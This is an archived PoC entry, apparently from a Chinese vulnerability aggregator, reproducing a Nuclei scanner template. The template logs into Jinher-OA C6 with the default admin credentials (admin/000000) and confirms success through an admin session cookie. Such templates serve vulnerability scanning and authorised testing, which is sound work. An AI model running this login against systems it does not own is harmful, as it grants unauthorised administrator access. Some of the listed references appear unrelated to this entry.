---
title: 'jinher-oa-default-login: Jinher-OA C6 - Default Admin Discovery'
cve: ''
severity: 高危
type: ''
vendor: ''
product: jinher-oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jinher/jinher-oa-default-login.yaml
biupoc_url: https://poc.biu.life/ti/auq-yjnXDm9Cp_9KPxchixU1istU-rBc6RqodWjQJfg7TklBx9En5GQKe6vyffztm5XokhnBf5ozKKRKB0KED6qCwcsBm6HWQmPHnC1i
references:
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/Esonhugh/Nuclei-Template-Backup/blob/Backup/TEMPLATES-STATS.md
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%20jc6%20clobfield%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-OpenFile.aspx-%E5%90%8E%E5%8F%B0%E8%B6%8A%E6%9D%83%E6%95%8F%E6%84%9F%E6%96%87%E4%BB%B6%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/issues/7990
- https://www.sentinelone.com/vulnerability-database/cve-2025-10090/
---

# jinher-oa-default-login: Jinher-OA C6 - Default Admin Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/auq-yjnXDm9Cp_9KPxchixU1istU-rBc6RqodWjQJfg7TklBx9En5GQKe6vyffztm5XokhnBf5ozKKRKB0KED6qCwcsBm6HWQmPHnC1i) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinher-oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jinher-OA C6 default admin credentials were discovered.

## PoC

```yaml
id: jinher-oa-default-login

info:
  name: Jinher-OA C6 - Default Admin Discovery
  author: ritikchaddha
  severity: high
  description: Jinher-OA C6 default admin credentials were discovered.
  reference:
    - https://github.com/nu0l/poc-wiki/blob/main/%E9%87%91%E5%92%8COA-C6-default-password.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: jinher,default-login,vuln

http:
  - raw:
      - |
        POST /c6/Jhsoft.Web.login/AjaxForLogin.aspx HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        type=login&loginCode={{base64("{{username}}")}}&pwd={{base64("{{password}}")}}&

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - "000000"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "ÏµÍ³¹ÜÀíÔ±|"
          - "ÄúºÃ|||"
        condition: and

      - type: word
        part: header
        words:
          - "SessionIDAdmin="

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ba4568c1950172507294153c10c74d83a64bc97a870faa778c546d725498398f022100971b93ae92f283978387cf9dfa64dd5fc4f67d97dbd126b9d3c15c502e900725:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jinher-oa-default-login-jinher-oa-c6-default-admin-discovery.yaml`](../../pocs/2025/2025_jinher-oa-default-login-jinher-oa-c6-default-admin-discovery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jinher/jinher-oa-default-login.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/Esonhugh/Nuclei-Template-Backup/blob/Backup/TEMPLATES-STATS.md
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%20jc6%20clobfield%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-OpenFile.aspx-%E5%90%8E%E5%8F%B0%E8%B6%8A%E6%9D%83%E6%95%8F%E6%84%9F%E6%96%87%E4%BB%B6%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/issues/7990
- https://www.sentinelone.com/vulnerability-database/cve-2025-10090/
